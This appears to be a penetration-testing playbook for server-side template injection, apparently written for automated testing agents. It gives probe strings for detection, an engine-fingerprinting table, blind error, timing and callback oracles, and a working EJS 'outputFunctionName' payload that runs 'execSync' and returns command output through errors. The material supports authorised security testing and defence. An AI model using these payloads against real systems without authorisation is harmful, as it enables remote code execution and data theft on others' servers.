# SSTI — Detection, Engine Identification & Blind Oracles

**Operator-provisioned:** Tplmap / SSTImap and, for the interactsh OOB workflow,
`interactsh-client`. Check `command -v tplmap`, `command -v sstimap` and
`command -v interactsh-client` for the chosen workflow; if its required executable is
missing, hand back that exact prerequisite. Workers never install or reimplement it
(`rules/core.md` §5). Callback destinations must be approved.

## Confirm evaluation: plaintext vs code context

**Plaintext context** — input sits in the template body as its own value; a math probe returns the
computed value, not the literal:
```bash
curl -g 'https://target.com/page?name={{7*7}}'
# → "Hello 49!" confirms template evaluation, not just string echo
```
Try several engine syntaxes and see which evaluates (each maps to a family — see the matrix below):
```
a{{bar}}b   a{{7*7}}   {var}   ${7*7}   {{7*7}}   <%= 7*7 %>   @(7*7)   #set($x=7*7)$x   {7*7}   #{7*7}
```

**Code context** — input lands *inside* an existing template statement (e.g. as a variable name);
confirm by breaking the statement and observing a structural change, not an expression value:
```
personal_greeting=username         → "Hello user01"        (baseline)
personal_greeting=username<tag>    → "Hello"               (broke the statement — blank response)
personal_greeting=username}}<tag>  → "Hello user01 <tag>"  (closed the statement, injected raw HTML after)
```

## Engine-identification probe matrix

Once evaluation is confirmed, differentiate: the RCE gadget is engine-specific. Automate with Tplmap/SSTImap.

| Probe | Result | Likely engine → reference |
|---|---|---|
| `${7*7}` → `49` | 49 | Freemarker / Thymeleaf / JSP-EL → `java.md` |
| `#set($x=7*7)$x` → `49` | 49 | Velocity → `java.md` |
| `{{7*7}}` → `49`, then `{{7*'7'}}` → `7777777` | Python string-repeat | Jinja2 → `python.md` |
| `{{7*7}}` → `49`, then `{{7*'7'}}` → `49` | PHP int-juggle | Twig → `php.md` |
| `{7*7}` → `49` | 49 | Smarty → `php.md` |
| `<%= 7*7 %>` → `49` | 49 | ERB (Ruby) → `ruby.md`, or EJS (Node) → `nodejs.md` |
| `@(7*7)` → `49` | 49 | Razor (.NET) → `dotnet.md` |
| `#{7*7}` → `49` | 49 | Slim (Ruby) / Thymeleaf inline → `ruby.md` / `java.md` |
| `{{.}}` dumps the context object | struct dump | Go text/template → `go.md` |
| `{{7*7}}` → error `Could not parse the remainder` | no arithmetic | Django templates → `python.md` |
| `{{7*7}}` → `Parse error on line 1`, `got 'INVALID'`; `{{this}}` → `[object Object]` | logic-less | Handlebars → `nodejs.md` |

When probes are ambiguous, let Tplmap fingerprint it.

## Application objects in the context

**Signal:** evaluation confirmed, and names the app's own templates use answer (`user`, `product`), whether or not the
engine gives a route to code.
**Test:** read before you call:
- a dump (Django `{% debug %}`, Go `{{.}}`, Handlebars `{{#each this}}{{@key}}={{this}};{{/each}}`), then the names on
  the app's pages and forms;
- a method called with no or a wrong argument may answer with an error naming its class and signature;
- one that takes a path (avatar, attachment, export) reads a file back through the feature that serves it: call it with
  `/etc/hostname`, fetch what the feature serves, then restore the old value (gate: `state-change`);
- a method that deletes or overwrites runs only against your own test account or its fixtures, after you read what it
  removes (gate: `destructive`).

**Proof:** a secret or a file's content returned through the application.

## Blind SSTI — build an oracle before concluding "not vulnerable"

A template payload can **execute and still show nothing** when the sink has no channel back into the response; "the page rendered normally" is not a negative. Establish a blind observation channel **first**:
- **Error-exfiltration** — raise/throw with the data in the message so it surfaces in the error/500
  body: `throw new Error('MARK::'+data)` (Node), a forced traceback carrying `__globals__` output or
  `raise Exception(out)` (Python), an exception wrapping `Runtime.exec` output (JVM). The error page
  *is* your stdout.
- **Timing** — a `sleep`/`setTimeout`/`Thread.Sleep` of N seconds proves execution by response delay
  when no content channel exists.
- **Out-of-band** — a DNS/HTTP callback (interactsh/Burp Collaborator) proves reachability even when
  neither content nor errors surface.

Only a sink proven silent *by a positive oracle* is a real negative.

## Compiled-template option injection (a distinct sub-class — EJS `outputFunctionName`, CVE-2022-29078)

Several engines compile a template into a **function** whose source is assembled from the engine's **options**: inject an option and you inject code into the generated function, with **no template-body access**. EJS is the canonical case; the same shape applies to `lodash.template`, Pug, and Handlebars compile options (per-engine names in `nodejs.md`).

- **Mechanism** — EJS concatenates `outputFunctionName` *as an identifier into the generated function
  source*. `outputFunctionName = x;<code>;s` breaks out of the identifier position, runs your
  statements, then `s` re-opens a valid identifier so the function still compiles.
- **Confirmation oracle** — bare `x;return execSync('id').toString();//` *executes* but the return
  value never surfaces (blind — above). Wrap it to exfil via error:
  `x;throw new Error('OUT::'+require('child_process').execSync('id').toString());s`.
- **Request-location gotcha** — the sink often reads options from `req.query`
  (`const settings = req.query.settings || {}`), so a **body-encoded** `settings[...]` param silently
  never reaches the engine. Promote it to the query string while keeping POST:
  `curl -G -X POST … --data-urlencode 'settings[outputFunctionName]=…'`.
- **Generalization** — once the splice lands it's a general command-exec primitive: parameterise the
  command, swap the error-exfil for a `sleep` timing oracle, and read the app's own source for the exact option name and request location. The same option surface is reachable via **prototype pollution** — see `web-injection-prototype-pollution`.

Read the app's source to confirm user input reaches template **compilation** (RCE) rather than a data slot (no SSTI); a confirmed-but-sandboxed evaluation is an **XSS downgrade**, not a dead end.
